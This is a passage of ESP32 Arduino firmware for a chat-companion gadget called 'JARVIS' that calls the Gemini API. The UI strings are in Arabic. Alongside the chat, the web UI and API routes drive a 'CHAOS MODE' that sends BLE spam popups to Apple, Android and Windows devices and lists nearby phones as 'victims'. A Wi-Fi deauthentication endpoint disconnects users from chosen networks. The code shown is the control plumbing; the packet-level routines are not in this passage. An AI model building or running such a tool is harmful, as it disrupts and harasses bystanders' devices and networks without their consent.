.stat span{color:var(--c)}
/* Chaos banner */
.chaos-banner{background:#1a0005;border:2px solid var(--r);border-radius:11px;padding:8px;text-align:center;animation:blink 1s infinite;margin-bottom:8px;font-size:13px;color:var(--r);font-weight:bold}
@keyframes blink{0%,100%{border-color:var(--r)}50%{border-color:#ff7700}}
/* SSE status */
.sse-dot{width:7px;height:7px;border-radius:50%;background:var(--g);display:inline-block;vertical-align:middle;margin-right:4px}
.sse-dot.disconn{background:var(--r)}
a{color:var(--c);text-decoration:none}
.tip{font-size:11px;color:var(--d);margin-top:4px}
/* Tabs content */
.tabpane{display:none}.tabpane.active{display:block}
/* Vendor badge */
.vbadge{font-size:9px;padding:1px 5px;border-radius:8px;background:#1a3040;color:var(--c);margin-right:4px}
</style></head><body>
<div class="hdr">
  <h1>⬡ JARVIS ⬡</h1>
  <div class="st"><span class="sse-dot" id="ssedot"></span><span id="ssestat">جاري الاتصال...</span></div>
</div>
<div class="tabs" id="tabbar" style="display:none"></div>
<div class="w" id="main">
)HTML";

// PAGE_MAIN — يحتوي JS مُدمج من jarvis_ui.h (لتجنب Arduino preprocessor issues)
// الـ JavaScript الكامل في PAGE_MAIN_JS (defined in jarvis_ui.h)
const char PAGE_MAIN_PLACEHOLDER[] PROGMEM = R"HTML(PLACEHOLDER_DO_NOT_USE
const TABS=[
  {id:'chat',   icon:'x', label:'Chat'}
];
let curTab='chat', seq=-1, busy=false, state={};

// ── Build tabs ──
function buildTabs(){
  const tb=document.getElementById('tabbar');
  tb.innerHTML=TABS.map(t=>`<button class="tab${t.id===curTab?' active':''}" onclick="switchTab('${t.id}')">${t.icon} ${t.label}</button>`).join('');
}

function switchTab(id){
  curTab=id; buildTabs(); renderCurrent();
}

// ── Tab renderers ──
function renderCurrent(){
  const m=document.getElementById('main');
  if(curTab==='chat')    m.innerHTML=renderChat();
  else if(curTab==='victims') m.innerHTML=renderVictims();
  else if(curTab==='wifi') m.innerHTML=renderWifi();
  else if(curTab==='ctrl') m.innerHTML=renderCtrl();
  else if(curTab==='info') m.innerHTML=renderInfo();
  afterRender();
}

function sigColor(r){const p=Math.max(0,Math.min(100,(r+100)*2));return p>60?'#00cc44':p>30?'#ffdd00':'#ff3030'}
function sigBar(r,w=50){const p=Math.max(0,Math.min(100,(r+100)*2));return `<div class="bar" style="width:${p*w/100}px;background:${sigColor(r)}"></div>`}
function typeIcon(t){return t==1?'🍎':t==2?'🤖':t==3?'🪟':'📱'}

// ── Chat ──
let chatLog=[];
function renderChat(){
  return `
<div class="chaos-banner" id="cb" style="${state.chaos?'':'display:none'}">🔴 CHAOS MODE — BLE SPAM نشط!</div>
<div class="card"><div id="log">${chatLog.map(m=>`<div class="m ${m.c}">${esc(m.t)}</div>`).join('')}</div></div>
<div class="card">
  <div class="row" style="margin-bottom:6px">
    <input id="q" placeholder="احچي ويه جارفس..." autocomplete="off">
    <button id="sb" onclick="send()">↑</button>
  </div>
  <div class="tip">جرب: وقت | نكتة | حقيقة | chaos | وضعي</div>
</div>`;
}
function addMsg(cls,txt){chatLog.push({c:cls,t:txt});if(chatLog.length>60)chatLog.shift();if(curTab==='chat'){const l=document.getElementById('log');if(l){const d=document.createElement('div');d.className='m '+cls;d.textContent=txt;l.appendChild(d);l.scrollTop=1e9;}} }
function esc(s){const d=document.createElement('div');d.textContent=s;return d.innerHTML;}

// ── BLE Victims ──
function renderVictims(){
  const v=state.victims||[];
  return `
<div class="card">
  <div class="section-title">ضحايا البلوتوث <span style="color:var(--r)">${v.length}</span></div>
  ${v.length?v.slice(0,30).map(v=>`
  <div class="victim">
    ${sigBar(v.rssi,60)}
    <div class="vrow">
      <span>${typeIcon(v.type)} <span class="vbadge">${v.vendor||''}</span>${esc(v.name||v.addr)}</span>
      <span style="color:var(--d)">${v.rssi}dBm</span>
    </div>
    <div class="vendor">${v.addr}</div>
  </div>`).join(''):'<div style="color:var(--d);padding:8px">لا ضحايا — فعّل CHAOS MODE</div>'}
</div>`;
}

// ── WiFi ──
function renderWifi(){
  const w=state.wifi||[];
  return `
<div class="card">
  <div class="section-title" style="margin-bottom:6px">شبكات WiFi <span style="color:var(--c)">${w.length}</span>
    <button class="g" style="float:left;padding:4px 10px;font-size:11px" onclick="wifiScan()">📡 Scan</button>
  </div>
  <div id="wflist">
  ${w.length?w.map(n=>{const p=Math.max(0,Math.min(100,(n.rssi+100)*2));return`
  <div class="wifi-row">
    <div class="wifi-bar" style="background:${sigColor(n.rssi)};width:${p*0.4}px;height:4px;border-radius:2px"></div>
    ${n.enc?'🔒':'🔓'} <b>${esc(n.ssid||'(hidden)')}</b>
    <span style="color:var(--d);margin-left:auto">ch${n.ch} ${n.rssi}dBm</span>
    <button class="g" style="padding:2px 7px;font-size:10px;margin-left:4px" onclick="deauth('${n.bssid||''}',${n.ch})">⚡</button>
  </div>`}).join(''):'<div style="color:var(--d);padding:8px">اضغط Scan للبحث</div>'}
  </div>
</div>`;
}

// ── Control ──
function renderCtrl(){
  return `
<div class="card">
  <div class="section-title">CHAOS Control</div>
  <div class="row" style="margin-bottom:8px">
    <button class="r" style="flex:1" onclick="chaos(true)">😈 CHAOS ON</button>
    <button class="g" style="flex:1" onclick="chaos(false)">😇 OFF</button>
  </div>
  <div class="row" style="margin-bottom:8px">
    <button class="o" style="flex:1" onclick="wifiScan()">📡 WiFi Scan</button>
    <button class="pu" style="flex:1" onclick="clearMem()">🧠 مسح الذاكرة</button>
  </div>
  <label>BLE SPAM Target:</label>
  <select id="spamType" onchange="setSpam(this.value)">
    <option value="0">🍎 Apple — AirDrop Popup</option>
    <option value="1">🤖 Android — Fast Pair</option>
    <option value="2">🪟 Windows — Swift Pair</option>
    <option value="3" selected>🔥 الكل — دور</option>
  </select>
</div>
<div class="card">
  <div class="section-title">مشاعر العيون</div>
  <div class="moods">
    <button class="g" onclick="mood('happy')">😊</button>
    <button class="g" onclick="mood('excited')">🤩</button>
    <button class="g" onclick="mood('love')">😍</button>
    <button class="g" onclick="mood('surprised')">😮</button>
    <button class="g" onclick="mood('smug')">😏</button>
    <button class="g" onclick="mood('angry')">😠</button>
    <button class="g" onclick="mood('sad')">😢</button>
    <button class="g" onclick="mood('sleepy')">😴</button>
    <button class="g" onclick="mood('chaos')">😈</button>
    <button class="g" onclick="mood('normal')">😐</button>
  </div>
  <div class="row" style="margin-top:8px">
    <input id="saytxt" placeholder="نص على الشاشة...">
    <button class="g" onclick="say()">اعرض</button>
  </div>
</div>`;
}

// ── Info ──
function renderInfo(){
  const s=state;
  return `
<div class="card">
  <div class="section-title">حالة JARVIS</div>
  ${[
    ['المزاج',s.mood||'---'],
    ['الوقت',s.time||'---'],
    ['Uptime',s.uptime||'---'],
    ['الذاكرة',(s.mem||0)+'/50 رسالة'],
    ['CHAOS MODE',s.chaos?'🔴 نشط':'⚫ متوقف'],
    ['BT Victims',(s.victims?.length||0)+' جهاز'],
    ['WiFi Nets',(s.wifi?.length||0)+' شبكة'],
    ['CONSOLE',s.console_online?'🟢 متصل':'🔴 offline'],
  ].map(([k,v])=>`<div class="stat">${k}<span>${v}</span></div>`).join('')}
</div>
<div class="card" style="text-align:center;display:flex;gap:8px;flex-wrap:wrap">
  <a href="/settings" style="flex:1"><button class="g" style="width:100%">⚙️ الإعدادات</button></a>
  <a href="/stats" style="flex:1"><button class="g" style="width:100%">📊 الإحصائيات</button></a>
  <a href="/update" style="flex:1"><button class="pu" style="width:100%">🔄 OTA Update</button></a>
</div>`;
}

// ── SSE connection ──
let evtSrc=null;
function connectSSE(){
  if(evtSrc){evtSrc.close();}
  evtSrc=new EventSource('/api/sse');
  evtSrc.onopen=()=>{
    document.getElementById('ssedot').className='sse-dot';
    document.getElementById('ssestat').textContent='متصل';
  };
  evtSrc.onerror=()=>{
    document.getElementById('ssedot').className='sse-dot disconn';
    document.getElementById('ssestat').textContent='انقطع — يعيد الاتصال...';
    setTimeout(connectSSE,4000);
  };
  evtSrc.addEventListener('state',e=>{
    try{
      const s=JSON.parse(e.data);
      const prevSeq=seq;
      state=s; seq=s.seq;
      // تحديث حي بدون إعادة رسم كاملة
      if(curTab==='chat'){
        const cb=document.getElementById('cb');
        if(cb) cb.style.display=s.chaos?'':'none';
        // ظهر رد AI جديد
        if(s.seq!==prevSeq&&!s.busy&&!s.error&&s.reply){
          const w=document.getElementById('ai-typing');
          if(w){w.remove();}
          addMsg('j',s.reply);
          busy=false;
          const sb=document.getElementById('sb');
          if(sb) sb.disabled=false;
          const q=document.getElementById('q');
          if(q) q.focus();
        } else if(s.seq!==prevSeq&&s.error&&s.error.length){
          const w=document.getElementById('ai-typing');
          if(w){w.remove();}
          addMsg('e','خطأ: '+s.error);
          busy=false;
          const sb=document.getElementById('sb');
          if(sb) sb.disabled=false;
        }
      } else if(curTab==='victims'){
        renderCurrent();
      } else if(curTab==='wifi'){
        renderCurrent();
      } else if(curTab==='info'){
        renderCurrent();
      }
    }catch(err){}
  });
  evtSrc.addEventListener('victim',e=>{
    try{
      const v=JSON.parse(e.data);
      // أضفه للقائمة المحلية
      if(!state.victims) state.victims=[];
      const idx=state.victims.findIndex(x=>x.addr===v.addr);
      if(idx>=0) state.victims[idx]={...state.victims[idx],...v};
      else state.victims.push(v);
      if(curTab==='victims') renderCurrent();
    }catch{}
  });
}

// ── Actions ──
async function send(){
  const q=document.getElementById('q');
  const sb=document.getElementById('sb');
  if(!q||!sb) return;
  const t=q.value.trim();
  if(!t||busy) return;
  q.value='';
  addMsg('u',t);
  busy=true; sb.disabled=true;
  const r=await fetch('/api/chat',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'msg='+encodeURIComponent(t)});
  if(r.status!==200){addMsg('e','مشغول — انتظر');busy=false;sb.disabled=false;return;}
  // أضف رسالة انتظار
  const log=document.getElementById('log');
  if(log){
    const w=document.createElement('div');
    w.className='m j'; w.id='ai-typing'; w.textContent='... يفكر 🤔';
    log.appendChild(w); log.scrollTop=1e9;
  }
}
function mood(m){fetch('/api/mood?m='+m);}
function say(){const t=document.getElementById('saytxt');if(t&&t.value.trim()){fetch('/api/say?t='+encodeURIComponent(t.value));t.value='';}}
async function chaos(on){await fetch('/api/chaos?on='+(on?'1':'0'));}
async function wifiScan(){
  if(curTab==='wifi'){
    const wf=document.getElementById('wflist');
    if(wf) wf.innerHTML='<div style="color:var(--d);padding:8px">🔍 جاري المسح...</div>';
  }
  await fetch('/api/wifi_scan');
}
async function setSpam(t){await fetch('/api/spam_type?t='+t);}
async function clearMem(){if(confirm('مسح كل ذاكرة JARVIS؟'))await fetch('/api/clear_mem');}
async function deauth(bssid,ch){
  if(!bssid)return;
  await fetch('/api/deauth?bssid='+encodeURIComponent(bssid)+'&ch='+ch);
}

function afterRender(){
  if(curTab==='chat'){
    const q=document.getElementById('q');
    if(q) q.addEventListener('keydown',e=>{if(e.key==='Enter'&&!e.shiftKey){e.preventDefault();send();}});
    const log=document.getElementById('log');
    if(log) log.scrollTop=1e9;
  }
}

// ── Init ──
buildTabs(); renderCurrent();
addMsg('j','هلا بيك! JARVIS v5.0 جاهز 😈\nجرب: نكتة | حقيقة | chaos | وضعي');
connectSSE();
</script></div></body></html>
)HTML";

String statsPage(){
  String h=FPSTR(PAGE_HEAD);
  h+="<div class='card'><div class='section-title'>إحصائيات CHAOS</div>";
  auto row=[&](const char *k,const String &v){
    h+="<div class='stat'>"+String(k)+"<span>"+v+"</span></div>";
  };
  row("الضحايا الكليون",String(stats.totalVictims));
  row("Apple hits",String(stats.appleHits));
  row("Android hits",String(stats.androidHits));
  row("Windows hits",String(stats.windowsHits));
  row("SPAM أُرسل",String(stats.spamSent));
  row("دورات SSID",String(stats.ssidRotations));
  row("شبكات WiFi شُوفت",String(stats.wifiNetsSeen));
  row("وقت التشغيل",uptimeStr());
  row("الذاكرة",String(histCount)+"/"+String(HIST_MAX)+" رسالة");
  if(chaosMode&&chaosStartTime){
    uint32_t sec=(millis()-chaosStartTime)/1000;
    row("جلسة CHAOS الحالية",String(sec)+"s");
  }
  h+="</div>";
  h+="<div class='card'><div class='section-title'>الضحايا الحاليون</div>";
  for(int i=0;i<victimCount&&i<20;i++){
    const char *icon="📱";
    if(victims[i].type==1) icon="🍎";
    else if(victims[i].type==2) icon="🤖";
    else if(victims[i].type==3) icon="🪟";
    h+="<div class='victim'>"+String(icon)+" "+htmlEscape(victims[i].name.length()?victims[i].name:victims[i].addr);
    h+=" <span style='color:var(--d)'>"+String(victims[i].rssi)+"dBm</span></div>";
  }
  if(!victimCount) h+="<div style='color:var(--d)'>لا ضحايا — فعّل CHAOS MODE</div>";
  h+="</div>";
  h+="<a href='/'>← رجوع للمحادثة</a>";
  h+="</div></body></html>";
  return h;
}

String settingsForm(bool setup){
  String h=FPSTR(PAGE_HEAD);
  h+=setup?"<div class='sub'>إعداد جارفس GENESIS v4.0</div>":"<div class='sub'><a href='/'>← رجوع</a></div>";
  h+="<form method='POST' action='/save'><div class='card'>";
  h+="<label>شبكة الواي فاي</label>";
  if(setup){
    int n=WiFi.scanComplete();
    h+="<select onchange=\"document.getElementById('ss').value=this.value\"><option value=''>— اختر شبكة —</option>";
    for(int i=0;i<n&&i<20;i++){
      String s=htmlEscape(WiFi.SSID(i));
      h+="<option value='"+s+"'>"+s+" ("+String(WiFi.RSSI(i))+"dBm)</option>";
    }
    h+="</select>";
  }
  h+="<input id='ss' name='ssid' placeholder='اسم الشبكة' value='"+htmlEscape(cfgSsid)+"'>";
  h+="<input name='pass' type='password' placeholder='";
  h+=(cfgPass.length()?"محفوظ (فارغ=نفس الباسورد)":"باسورد WiFi");
  h+="'>";
  h+="</div><div class='card'>";
  h+="<label>مفتاح Gemini API (من aistudio.google.com)</label>";
  h+="<input name='key' type='password' placeholder='";
  h+=(cfgKey.length()?"محفوظ ✓ (فارغ=نفس المفتاح)":"AQ. أو AIza...");
  h+="'>";
  h+="<label>الموديل</label>";
  h+="<input name='model' value='"+htmlEscape(cfgModel)+"' placeholder='gemini-2.5-flash'>";
  h+="<label>اسمك</label><input name='name' value='"+htmlEscape(cfgName)+"' placeholder='Jka'>";
  h+="<label>IP جهاز CONSOLE (CYD) اختياري</label>";
  h+="<input name='console_ip' placeholder='192.168.69.xxx' value='"+htmlEscape(cfgConsoleIP)+"'>";
  h+="<label>مدينتك (للطقس)</label>";
  h+="<input name='city' value='"+htmlEscape(cfgCity)+"' placeholder='Baghdad'>";
  h+="<label>BLE SPAM الافتراضي</label>";
  h+="<select name='spam_type'>";
  const char *sn[]={"Apple (AirDrop)","Android (Fast Pair)","Windows (Swift Pair)","الكل (دور)"};
  for(int i=0;i<4;i++) h+="<option value='"+String(i)+"'"+(bleSpamType==i?" selected":"")+">"+sn[i]+"</option>";
  h+="</select>";
  h+="</div><button style='width:100%'>حفظ وإعادة تشغيل</button></form>";
  if(!setup){
    h+="<div class='card'>";
    h+="<button class='g' style='width:100%;margin-bottom:8px' onclick='if(confirm(\"مسح كل الإعدادات?\"))location=\"/forget\"'>مسح كل الإعدادات</button>";
    h+="<button class='pu' style='width:100%' onclick='location=\"/update\"'>OTA Update</button>";
    h+="</div>";
  }
  h+="</div></body></html>";
  return h;
}

void handleSave(){
  String s=server.arg("ssid"),p=server.arg("pass"),k=server.arg("key");
  String m=server.arg("model"),n=server.arg("name"),ci=server.arg("console_ip");
  String st2=server.arg("spam_type"),cy2=server.arg("city");
  s.trim();k.trim();m.trim();n.trim();ci.trim();cy2.trim();
  if(s.length()) prefs.putString("ssid",s);
  if(p.length()) prefs.putString("pass",p);
  if(k.length()) prefs.putString("key",k);
  if(m.length()) prefs.putString("model",m);
  if(n.length()) prefs.putString("name",n);
  if(ci.length()) prefs.putString("console_ip",ci);
  if(cy2.length()) prefs.putString("city",cy2);
  if(st2.length()) prefs.putInt("spam_type",st2.toInt());
  String h=FPSTR(PAGE_HEAD);
  h+="<div class='card' style='text-align:center'>✅ انحفظ! جارفس يعيد التشغيل...<br><br>بعد ثانية: <b dir='ltr'>http://jarvis.local</b></div></div></body></html>";
  server.send(200,"text/html; charset=utf-8",h);
  delay(1500); ESP.restart();
}

void setupRoutes(){
  server.on("/",HTTP_GET,[](){
    touch();
    if(apMode){ server.send(200,"text/html; charset=utf-8",settingsForm(true)); return; }
    String h=FPSTR(PAGE_HEAD); h+=FPSTR(PAGE_MAIN);
    server.send(200,"text/html; charset=utf-8",h);
  });

  // ─── SSE endpoint ─────────────────────────────────────────
  server.on("/api/sse",HTTP_GET,[](){
    touch();
    // ابحث عن slot فارغ
    int slot=-1;
    for(int i=0;i<SSE_MAX_CLIENTS;i++){
      if(!sseClients[i].active||!sseClients[i].client.connected()){slot=i;break;}
    }
    if(slot<0){server.send(503,"text/plain","Too many SSE clients");return;}
    // أرسل headers بشكل يدوي لأن WebServer لا يدعم streaming
    WiFiClient c=server.client();
    c.print("HTTP/1.1 200 OK\r\n");
    c.print("Content-Type: text/event-stream\r\n");
    c.print("Cache-Control: no-cache\r\n");
    c.print("Connection: keep-alive\r\n");
    c.print("Access-Control-Allow-Origin: *\r\n");
    c.print("\r\n");
    // أرسل الحالة الحالية فوراً
    sseClients[slot].client=c;
    sseClients[slot].active=true;
    sseClients[slot].lastPing=millis();
    ssePushState(); // أرسل state أول مرة
    // server.send مش مطلوب — الاتصال مفتوح
  });
  server.on("/settings",HTTP_GET,[](){
    server.send(200,"text/html; charset=utf-8",settingsForm(apMode));
  });
  server.on("/stats",HTTP_GET,[](){
    server.send(200,"text/html; charset=utf-8",statsPage());
  });
  server.on("/save",HTTP_POST,handleSave);
  server.on("/forget",HTTP_GET,[](){
    prefs.clear(); memClear();
    server.send(200,"text/html","<meta charset='utf-8'>تم المسح. إعادة تشغيل...");
    delay(1000); ESP.restart();
  });
  // ─── OTA update ──────────────────────────────────────────
  server.on("/update",HTTP_GET,[](){
    String h=FPSTR(PAGE_HEAD);
    h+="<div class='card'><div class='section-title'>OTA Firmware Update</div>";
    h+="<form method='POST' action='/do_update' enctype='multipart/form-data'>";
    h+="<input type='file' name='firmware' accept='.bin'>";
    h+="<button style='width:100%;margin-top:8px'>رفع الفيرموير</button></form></div></div></body></html>";
    server.send(200,"text/html; charset=utf-8",h);
  });
  server.on("/do_update",HTTP_POST,[](){
    String msg=Update.hasError()?"فشل التحديث 😢":"تم التحديث! جارفس يعيد التشغيل...";
    String h=FPSTR(PAGE_HEAD);
    h+="<div class='card'>"+msg+"</div></div></body></html>";
    server.send(200,"text/html; charset=utf-8",h);
    if(!Update.hasError()){delay(1000);ESP.restart();}
  },[&](){
    HTTPUpload &up=server.upload();
    if(up.status==UPLOAD_FILE_START){
      Update.begin();
    } else if(up.status==UPLOAD_FILE_WRITE){
      Update.write(up.buf,up.currentSize);
    } else if(up.status==UPLOAD_FILE_END){
      Update.end(true);
    }
  });
  // ─── Chat API ────────────────────────────────────────────
  server.on("/api/chat",HTTP_POST,[](){
    String msg=server.arg("msg"); msg.trim();
    if(!msg.length()){ server.send(400,"application/json","{\"ok\":false}"); return; }
    bool ok=askAI(msg);
    server.send(ok?200:409,"application/json",ok?"{\"ok\":true}":"{\"ok\":false,\"busy\":true}");
  });
  // ─── State ───────────────────────────────────────────────
  server.on("/api/state",HTTP_GET,[](){
    JsonDocument d;
    xSemaphoreTake(aiLock,portMAX_DELAY);
    d["busy"]=(bool)aiBusy; d["seq"]=aiSeq;
    d["reply"]=aiLastReply; d["screen"]=aiLastScreen; d["error"]=aiError;
    xSemaphoreGive(aiLock);
    d["mood"]=MOOD_NAMES[mood]; d["time"]=clockStr(); d["date"]=dateStr();
    d["sleeping"]=isSleeping(); d["chaos"]=chaosMode;
    d["uptime"]=uptimeStr(); d["mem"]=histCount;
    d["console_online"]=consoleOnline;
    // victims
    JsonArray va=d["victims"].to<JsonArray>();
    for(int i=0;i<victimCount;i++){
      JsonObject v=va.add<JsonObject>();
      v["name"]=victims[i].name; v["addr"]=victims[i].addr;
      v["rssi"]=victims[i].rssi; v["type"]=victims[i].type;
      v["vendor"]=macVendor(victims[i].addr);
    }
    // wifi
    JsonArray wa=d["wifi"].to<JsonArray>();
    for(int i=0;i<wifiNetCount;i++){
      JsonObject w=wa.add<JsonObject>();
      w["ssid"]=wifiNets[i].ssid; w["rssi"]=wifiNets[i].rssi;
      w["ch"]=wifiNets[i].ch; w["enc"]=wifiNets[i].enc;
    }
    // stats
    d["stats"]["spamSent"]=stats.spamSent;
    d["stats"]["appleHits"]=stats.appleHits;
    d["stats"]["androidHits"]=stats.androidHits;
    d["stats"]["ssidRots"]=stats.ssidRotations;
    String o; serializeJson(d,o);
    server.send(200,"application/json",o);
  });
  // ─── Controls ────────────────────────────────────────────
  server.on("/api/mood",HTTP_GET,[](){
    touch(); setMood(moodFromName(server.arg("m")),20000);
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.on("/api/say",HTTP_GET,[](){
    touch(); String t=server.arg("t"); if(t.length()) showBubble(asciiOnly(t),12000);
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.on("/api/chaos",HTTP_GET,[](){
    touch();
    if(server.arg("on")=="1"&&!chaosMode) startChaos();
    else if(server.arg("on")!="1"&&chaosMode) stopChaos();
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.on("/api/wifi_scan",HTTP_GET,[](){
    WiFi.scanNetworks(true,true);
    rightPanel=RP_WIFI; rightPanelUntil=millis()+20000;
    server.send(200,"application/json","{\"ok\":true,\"scanning\":true}");
  });
  server.on("/api/spam_type",HTTP_GET,[](){
    int t=server.arg("t").toInt(); if(t>=0&&t<=3){bleSpamType=t;prefs.putInt("spam_type",t);}
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.on("/api/clear_mem",HTTP_GET,[](){
    memClear(); histCount=0;
    showBubble("Memory cleared! Fresh start ;)",4000);
    server.send(200,"application/json","{\"ok\":true}");
  });

  // ─── WiFi Deauth API ──────────────────────────────────────────
  server.on("/api/deauth",HTTP_GET,[](){
    if(server.arg("stop")=="1"){
      stopDeauth();
      server.send(200,"application/json","{\"ok\":true,\"deauth\":false}");
      return;
    }
    String bssid=server.arg("bssid");
    uint8_t ch=(uint8_t)server.arg("ch").toInt();
    if(ch<1||ch>13) ch=6;
    if(bssid.length()==17){
      startDeauth(bssid,ch);
      server.send(200,"application/json","{\"ok\":true,\"deauth\":true}");
    } else {
      server.send(400,"application/json","{\"error\":\"bssid required\"}");
    }
  });
  // ─── CONSOLE commands ─────────────────────────────────────
  server.on("/api/console_cmd",HTTP_POST,[](){
    String body=server.arg("plain");
    JsonDocument d;
    if(!deserializeJson(d,body)){
      const char *cmd=d["cmd"];
      if(cmd){
        String c=String(cmd);
        if(c=="chaos_on"&&!chaosMode) startChaos();
        else if(c=="chaos_off"&&chaosMode) stopChaos();
        else if(c=="mood") setMood(moodFromName(d["mood"]|"normal"),15000);
        else if(c=="say") showBubble(asciiOnly(d["text"]|""),8000);
        else if(c=="wifi_scan"){WiFi.scanNetworks(true,true);rightPanel=RP_WIFI;rightPanelUntil=millis()+20000;}
        else if(c=="ask_ai") askAI(d["prompt"]|"ما وضعك يا جارفس؟");
        else if(c=="deauth_start"){
          String bs=d["bssid"]|"";
          uint8_t ch=(uint8_t)(d["ch"]|6);
          if(bs.length()==17) startDeauth(bs,ch);
        }
        else if(c=="deauth_stop") stopDeauth();
        else if(c=="spam_type"){ int t=d["t"]|0; if(t>=0&&t<=3) bleSpamType=t; }
      }
    }
    server.send(200,"application/json","{\"ok\":true}");
  });
  server.onNotFound([](){
    if(apMode){ server.sendHeader("Location","http://192.168.4.1/",true); server.send(302,"text/plain",""); }
    else server.send(404,"text/plain","Not found");
  });
}

// ─── Buttons ─────────────────────────────────────────────────
const char *FACT_PROMPTS[]={
  "أعطني حقيقة علمية مجنونة ومدهشة بكلمة واحدة.",
  "أخبرني بحقيقة مثيرة عن بغداد أو تاريخ العراق القديم.",
  "أعطني حقيقة خارقة عن الفضاء لا يعرفها الكثير.",
  "أعطني نكتة ذكية مضحكة.",
  "أعطني فكرة إبداعية مفيدة بجملة واحدة.",
  "صف وضع CHAOS MODE الحالي بشكل درامي.",
  "أسعدني بشيء.",
};

void onShort(bool left){
  bool wasSl=isSleeping(); touch();
  // في وضع اللعبة — اضغط أي زر للعب
  if(rightPanel==RP_GAME){ gameTap(left); return; }
  if(rightPanel!=RP_EYES&&millis()<rightPanelUntil){ rightPanel=RP_EYES; return; }
  if(left){
    setMood(M_HAPPY,5000);
    if(wasSl) showBubble("Awake! Hello "+asciiOnly(cfgName),4000);
    else{ const char *g[]={"Hello! ","At your service, ","Ready, ","Standing by, "};
      showBubble(String(g[random(4)])+asciiOnly(cfgName),4000); }
  } else {
    setMood((Mood)((mood+1)%M_COUNT),15000);
    showBubble(String("Mood: ")+MOOD_NAMES[mood],2000);
  }
}

void onLong(bool left){
  touch();
  if(left){
    if(!askAI(FACT_PROMPTS[random(7)]))
      showBubble(apMode?"Setup WiFi first":"Thinking already...",3000);
  } else {
    // دور بين الشاشات: Eyes → Info → WiFi → ChaosStats → Game → Eyes
    if(rightPanel==RP_EYES){
      rightPanel=RP_INFO; rightPanelUntil=millis()+10000;
    } else if(rightPanel==RP_INFO){
      WiFi.scanNetworks(true,true);
      rightPanel=RP_WIFI; rightPanelUntil=millis()+20000;
    } else if(rightPanel==RP_WIFI){
      rightPanel=RP_CHAOS_STATS; rightPanelUntil=millis()+10000;
    } else if(rightPanel==RP_CHAOS_STATS){
      gameStart(); rightPanel=RP_GAME; rightPanelUntil=millis()+60000;
    } else {
      gameStop(); rightPanel=RP_EYES; rightPanelUntil=0;
    }
  }
}

void pollBtn(Btn &b, bool left){
  bool pressed=(digitalRead(b.pin)==LOW);
  uint32_t now=millis();
  if(pressed&&!b.down){ b.down=true; b.t0=now; b.longDone=false; }
  else if(pressed&&b.down&&!b.longDone&&now-b.t0>900){ b.longDone=true; onLong(left); }
  else if(!pressed&&b.down){ b.down=false; if(!b.longDone&&now-b.t0>30) onShort(left); }
}

void pollBoth(){
  bool l=(digitalRead(BTN_L)==LOW), r=(digitalRead(BTN_R)==LOW);
  uint32_t now=millis();
  if(l&&r&&!bothDown){ bothDown=true; bothT0=now; bothFired=false; }
  else if(l&&r&&bothDown&&!bothFired&&now-bothT0>3000){
    bothFired=true;
    if(chaosMode) stopChaos(); else startChaos();
  }
  if((!l||!r)&&bothDown) bothDown=false;
}

// ─── WiFi ─────────────────────────────────────────────────────
void startAP(){
  apMode=true;
  WiFi.mode(WIFI_AP_STA); WiFi.scanNetworks(true);
  WiFi.softAP("Jarvis-Setup"); delay(200);
  dns.start(53,"*",WiFi.softAPIP());
  setMood(M_SURPRISED);
}

bool connectSTA(){
  WiFi.mode(WIFI_STA); WiFi.setHostname("jarvis");
  WiFi.begin(cfgSsid.c_str(),cfgPass.c_str());
  uint32_t t0=millis();
  while(WiFi.status()!=WL_CONNECTED&&millis()-t0<20000){
    tLookX=20*sin(millis()/300.0);
    gfx->fillScreen(C_BG); drawEyes(52,0.7);
    gfx->setTextSize(1);gfx->setTextColor(C_DIM);gfx->setCursor(8,112);
    gfx->print("Connecting to ");gfx->setTextColor(C_WHITE);gfx->print(cfgSsid);
    gfx->flush(); delay(30);
  }
  return WiFi.status()==WL_CONNECTED;
}

// ─── Setup ───────────────────────────────────────────────────
void setup(){
  Serial.begin(115200);
  Serial.println("\n\n=== JARVIS v5.0 BOOT ===");

  // 1. init display FIRST, backlight AFTER
  pinMode(PIN_BL,OUTPUT); digitalWrite(PIN_BL,LOW); // off during init
  pinMode(BTN_L,INPUT_PULLUP);
  pinMode(BTN_R,INPUT);
  randomSeed(esp_random());

  if(!gfx->begin()){
    Serial.println("ERROR: gfx->begin() FAILED!");
    // even if fails, try to light BL so user knows device is alive
    analogWrite(PIN_BL,BL_BRIGHT);
    delay(5000);
  } else {
    Serial.println("gfx->begin() OK");
    // RED splash — proves display hardware works
    gfx->fillScreen(C_RED);
    gfx->setTextColor(C_WHITE); gfx->setTextSize(2);
    gfx->setCursor(10,55); gfx->print("JARVIS BOOT...");
    gfx->flush();
    analogWrite(PIN_BL,BL_BRIGHT); isDimmed=false; // backlight ON after first frame
    Serial.println("Display: RED splash shown");
    delay(800);
    gfx->fillScreen(C_BG); gfx->flush();
  }

  prefs.begin("jarvis",false);

  // Reset لما الزرين محجوزين وقت التشغيل
  if(digitalRead(BTN_L)==LOW&&digitalRead(BTN_R)==LOW){
    prefs.clear();
    gfx->setTextColor(C_ACC);gfx->setTextSize(2);
    gfx->setCursor(20,55);gfx->print("Settings reset!");
    gfx->flush(); delay(2000);
  }

  cfgSsid      = prefs.getString("ssid","");
  cfgPass      = prefs.getString("pass","");
  cfgKey       = prefs.getString("key", DEFAULT_GEMINI_KEY);
  if(cfgKey.length()==0&&strlen(DEFAULT_GEMINI_KEY)>0){
    cfgKey=DEFAULT_GEMINI_KEY; prefs.putString("key",cfgKey);
  }
  cfgModel     = prefs.getString("model", DEFAULT_MODEL);
  cfgName      = prefs.getString("name","Jka");
  cfgConsoleIP = prefs.getString("console_ip","");
  cfgCity      = prefs.getString("city","Baghdad");
  bleSpamType  = prefs.getInt("spam_type",3);

  memLoad();

  aiLock=xSemaphoreCreateMutex();
  xTaskCreatePinnedToCore(aiTask,"ai",18432,nullptr,1,nullptr,0);

  bootAnimation(); touch();

  if(cfgSsid.length()&&connectSTA()){
    apMode=false;
    configTzTime("<+03>-3","pool.ntp.org","time.google.com","time.cloudflare.com");
    MDNS.begin("jarvis"); MDNS.addService("http","tcp",80);
    setMood(M_HAPPY,5000);
    showBubble(cfgKey.length()?
      "GENESIS v4.0 online! jarvis.local ✓":
      "Add AI key: jarvis.local/settings",8000);
    WiFi.scanNetworks(true,true); // مسح أولي
    pingConsole();
  } else {
    startAP();
  }

